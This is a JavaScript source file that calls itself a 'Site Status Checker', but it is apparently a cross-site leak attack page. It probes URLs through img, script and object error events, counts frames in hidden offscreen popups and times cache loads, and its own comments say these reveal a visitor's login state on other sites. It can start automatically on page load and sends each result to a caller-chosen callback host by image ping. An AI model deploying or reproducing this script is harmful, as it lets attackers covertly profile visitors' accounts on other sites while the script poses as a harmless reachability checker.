(function () {
  'use strict';

  /* =========================================================
   * Site Status Checker — "tests if sites are reachable"
   *
   * Query parameters:
   *   targets  — comma-separated URLs to probe (required)
   *   mode     — error (default) | frame | cache
   *   cb       — callback base URL for image-ping result reports
   *   delay    — ms between probes (default 800)
   *
   * Modes:
   *   error   — embed via img/script/object, observe onload/onerror
   *   frame   — window.open + read cross-origin frames.length
   *   cache   — img onload timing (same-site oracle only;
   *             partitioned cache blocks cross-site cache probes)
   *
   * Callback format (image ping):
   *   {cb}?i={idx}&s={status}&d={ms}&m={element|frame_count}
   *   {cb}?done=1&n={total}   (sent once all probes complete)
   * ========================================================= */

  var params = new URLSearchParams(location.search);
  var targets = (params.get('targets') || '').split(',').filter(Boolean);
  var mode = params.get('mode') || 'error';
  var callback = params.get('cb') || '';
  var probeDelay = parseInt(params.get('delay'), 10) || 800;

  var VALID_MODES = { error: true, frame: true, cache: true };
  if (!VALID_MODES[mode]) mode = 'error';

  var statusEl = document.getElementById('statusMsg');
  var tbody = document.getElementById('resultsBody');
  var badgeEl = document.getElementById('modeBadge');

  var modeLabels = {
    error: 'reachability',
    frame: 'frame-count',
    cache: 'cached-timing'
  };
  badgeEl.textContent = modeLabels[mode];

  /* ---- Helpers ---- */

  function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
  function now() { return performance.now(); }

  function report(idx, data) {
    if (!callback) return;
    var q = '?i=' + idx
      + '&s=' + encodeURIComponent(data.status)
      + '&d=' + (data.time || 0)
      + '&m=' + (data.frames !== undefined ? 'f' + data.frames : data.element || '');
    new Image().src = callback + q;
  }

  function reportDone(total) {
    if (!callback) return;
    new Image().src = callback + '?done=1&n=' + total + '&m=' + mode;
  }

  /* ---- UI updates ---- */

  function setStatus(msg) {
    if (statusEl) statusEl.innerHTML = msg;
  }

  function addRow(idx, url, statusClass, statusText, detail, time) {
    if (!tbody) return;
    var tr = document.createElement('tr');
    tr.innerHTML = '<td>' + escHtml(url) + '</td>'
      + '<td class="' + statusClass + '">' + escHtml(statusText) + '</td>'
      + '<td>' + escHtml(detail) + '</td>'
      + '<td>' + (time != null ? time.toFixed(1) + 'ms' : '-') + '</td>';
    tbody.appendChild(tr);
  }

  function escHtml(s) {
    var d = document.createElement('div');
    d.appendChild(document.createTextNode(s));
    return d.innerHTML;
  }

  /* =========================================================
   *  Mode: error_event
   *
   *  Embed each URL as <img>, <script>, and <object>.
   *  Report onload/onerror outcome per element type.
   *  The server's status code determines which event fires
   *  (200 -> onload, 4xx/5xx -> onerror), leaking auth state.
   *
   *  Known: Firefox CVE-2025-5266 blocks script onload/onerror
   *  cross-origin.  img/object are not affected.
   * ========================================================= */

  function probeElement(url, tag, timeoutMs) {
    timeoutMs = timeoutMs || 8000;
    return new Promise(function (resolve) {
      var el;
      var started = now();
      var done = false;
      var timer = setTimeout(function () {
        if (!done) {
          done = true;
          cleanup();
          resolve({ status: 'timeout', time: now() - started, element: tag });
        }
      }, timeoutMs);

      function onloadFn() {
        if (done) return;
        done = true;
        clearTimeout(timer);
        cleanup();
        resolve({ status: 'reachable', time: now() - started, element: tag });
      }

      function onerrorFn() {
        if (done) return;
        done = true;
        clearTimeout(timer);
        cleanup();
        resolve({ status: 'blocked', time: now() - started, element: tag });
      }

      function cleanup() {
        if (el && el.parentNode) el.parentNode.removeChild(el);
        if (tag === 'img')  { el = null; return; }
        if (tag === 'script') { if (el) el.onerror = null; el = null; return; }
      }

      switch (tag) {
        case 'img':
          el = new Image();
          el.onload = onloadFn;
          el.onerror = onerrorFn;
          el.src = url;
          break;
        case 'script':
          el = document.createElement('script');
          el.onload = onloadFn;
          el.onerror = onerrorFn;
          el.src = url;
          document.body.appendChild(el);
          break;
        case 'object':
          el = document.createElement('object');
          el.data = url;
          el.type = 'text/html';
          el.style.display = 'none';
          el.onload = onloadFn;
          // object doesn't reliably fire onerror; use fallback
          el.onerror = onerrorFn;
          document.body.appendChild(el);
          break;
        default:
          resolve({ status: 'unknown', time: 0, element: tag });
      }
    });
  }

  async function runErrorProbe(url, idx) {
    // Try img (widest support, not affected by CVE-2025-5266)
    var result = await probeElement(url, 'img');
    // Taint: if url is not an image, onerror fires (still informative)
    // Also try object for non-image URL
    var objResult = await probeElement(url, 'object', 4000);
    return {
      status: result.status,
      time: result.time,
      element: 'img',
      objStatus: objResult.status,
      objTime: objResult.time
    };
  }

  /* =========================================================
   *  Mode: frame_counting
   *
   *  window.open each URL, wait for load, read
   *  popup.frames.length cross-origin (window.length IS
   *  in the cross-origin accessible property list).
   *
   *  Requires user gesture for window.open to avoid popup
   *  blocker.  If blocked, reports 'popup_blocked'.
   * ========================================================= */

  function probeFrameCount(url, waitMs) {
    waitMs = waitMs || 2500;
    return new Promise(function (resolve) {
      var started = now();
      var popup = window.open(url, '_blank', 'width=100,height=100,left=-9999,top=-9999');
      if (!popup || popup.closed) {
        resolve({ status: 'popup_blocked', frames: -1, time: 0 });
        return;
      }
      // Poll until popup loads or timeout; use a frame check attempt
      var pollStart = now();
      var pollTimer = setInterval(function () {
        if (popup.closed) {
          clearInterval(pollTimer);
          resolve({ status: 'closed_early', frames: -1, time: now() - started });
          return;
        }
        try {
          // window.length IS cross-origin accessible
          var n = popup.frames.length;
          clearInterval(pollTimer);
          var elapsed = now() - started;
          popup.close();
          resolve({ status: 'measured', frames: n, time: elapsed });
        } catch (e) {
          // Cross-origin access blocked (shouldn't happen for frames.length,
          // but defensive)
        }
      }, 200);

      // Timeout
      setTimeout(function () {
        clearInterval(pollTimer);
        try {
          var n = popup.frames.length;
          popup.close();
          resolve({ status: 'measured', frames: n, time: now() - started });
        } catch (e) {
          popup.close();
          resolve({ status: 'blocked', frames: -2, time: now() - started, error: e.message });
        }
      }, waitMs);
    });
  }

  async function runFrameProbe(url, idx) {
    return await probeFrameCount(url);
  }

  /* =========================================================
   *  Mode: cache_probe
   *
   *  Load each URL as <img> and measure onload timing.
   *  Cache hit = fast (<~100ms on LAN, <~300ms WAN).
   *  Cache miss = slower (full round-trip).
   *
   *  LIMITATION: Partitioned HTTP Cache (Chrome 2021+,
   *  Firefox 2022+) means cached resources from the target
   *  site may not be observable cross-site.  Best results
   *  when attacker page is on the same eTLD+1 as the target,
   *  or when the target uses an uncacheable redirect chain
   *  that bypasses partitioning.
   *
   *  Raw timing is reported; classify at the callback side.
   * ========================================================= */

  function measureLoadTime(url, timeoutMs) {
    timeoutMs = timeoutMs || 10000;
    return new Promise(function (resolve) {
      var img = new Image();
      var started = now();
      var done = false;

      var timer = setTimeout(function () {
        if (!done) {
          done = true;
          img.onload = img.onerror = null;
          resolve({ status: 'timeout', time: timeoutMs });
        }
      }, timeoutMs);

      img.onload = function () {
        if (done) return;
        done = true;
        clearTimeout(timer);
        resolve({ status: 'loaded', time: now() - started });
      };

      img.onerror = function () {
        if (done) return;
        done = true;
        clearTimeout(timer);
        // onerror can still be informative — the failure itself
        // may reveal state if the response path differs
        resolve({ status: 'error', time: now() - started });
      };

      img.src = url;
    });
  }

  async function runCacheProbe(url, idx) {
    // Cold load
    var cold = await measureLoadTime(url);
    // Brief pause, then warm load suggestion
    await sleep(300);
    var warm = await measureLoadTime(url);

    return {
      status: cold.status === 'loaded' ? ('cold_' + cold.time.toFixed()) : cold.status,
      time: cold.time,
      warmTime: warm.time,
      coldStatus: cold.status,
      warmStatus: warm.status
    };
  }

  /* =========================================================
   *  Main runner
   * ========================================================= */

  var dispatch = {
    error: runErrorProbe,
    frame: runFrameProbe,
    cache: runCacheProbe
  };

  async function run() {
    if (!targets.length) {
      setStatus('No targets specified. Add <code>?targets=URL1,URL2</code> to the URL.');
      return;
    }

    setStatus('Running ' + targets.length + ' probe(s) in <strong>' + modeLabels[mode] + '</strong> mode ...');
    var modeFn = dispatch[mode];

    for (var i = 0; i < targets.length; i++) {
      var url = targets[i];
      var rowIdx = i + 1;

      // Show spinner row
      if (tbody) {
        var tr = document.createElement('tr');
        tr.id = 'row-' + rowIdx;
        tr.innerHTML = '<td>' + escHtml(url) + '</td>'
          + '<td><span class="spinner"></span> probing</td>'
          + '<td>-</td><td>-</td>';
        tbody.appendChild(tr);
      }

      var result;
      try {
        result = await modeFn(url, i);
      } catch (e) {
        result = { status: 'error', time: 0, error: e.message };
      }

      // Report to callback
      report(i, result);

      // Update row
      var cls = (result.status === 'reachable' || result.status === 'measured' || result.status === 'loaded')
        ? 'pass' : (result.status === 'blocked' || result.status === 'error' || result.status === 'timeout')
        ? 'fail' : 'unknown';
      var label = (result.status === 'reachable') ? 'PASS'
        : (result.status === 'blocked') ? 'BLOCKED'
        : (result.status === 'measured') ? result.frames + ' frames'
        : (result.status === 'loaded') ? 'LOADED'
        : (result.status === 'popup_blocked') ? 'POPUP_BLOCKED'
        : (result.status === 'timeout') ? 'TIMEOUT'
        : result.status;

      var detail = '';
      if (mode === 'error' && result.element) {
        detail = 'via ' + result.element;
        if (result.objStatus) detail += ' (object: ' + result.objStatus + ')';
      }
      if (mode === 'frame' && result.frames >= 0) {
        detail = 'frame count';
      }
      if (mode === 'cache') {
        detail = 'cold: ' + (result.coldStatus || '?') + ' / warm: ' + (result.warmStatus || '?');
      }

      var row = document.getElementById('row-' + rowIdx);
      if (row) {
        row.innerHTML = '<td>' + escHtml(url) + '</td>'
          + '<td class="' + cls + '">' + escHtml(label) + '</td>'
          + '<td>' + escHtml(detail) + '</td>'
          + '<td>' + (result.time ? result.time.toFixed(1) + 'ms' : '-') + '</td>';
      }

      // Pace between probes
      if (i < targets.length - 1) await sleep(probeDelay);
    }

    setStatus('All probes complete. ' + targets.length + ' target(s) checked.');
    reportDone(targets.length);
  }

  /* ---- Start on page load if "auto" param present, else wait for start button ---- */

  var autoStart = params.get('auto');
  if (autoStart !== null) {
    run();
  } else {
    // Add a start button if none exists in the DOM
    var btn = document.getElementById('startBtn');
    if (!btn) {
      btn = document.createElement('button');
      btn.id = 'startBtn';
      btn.textContent = 'Run Status Check';
      btn.style.cssText = 'padding: .5rem 1.5rem; font-size: .875rem; font-weight: 500; ' +
        'background: #3b82f6; color: #fff; border: none; border-radius: 6px; cursor: pointer; ' +
        'margin-bottom: 1rem;';
      var container = document.querySelector('.info') || document.body;
      container.parentNode.insertBefore(btn, container.nextSibling);
    }
    btn.onclick = function () {
      btn.disabled = true;
      btn.textContent = 'Running ...';
      run();
    };
  }
})();
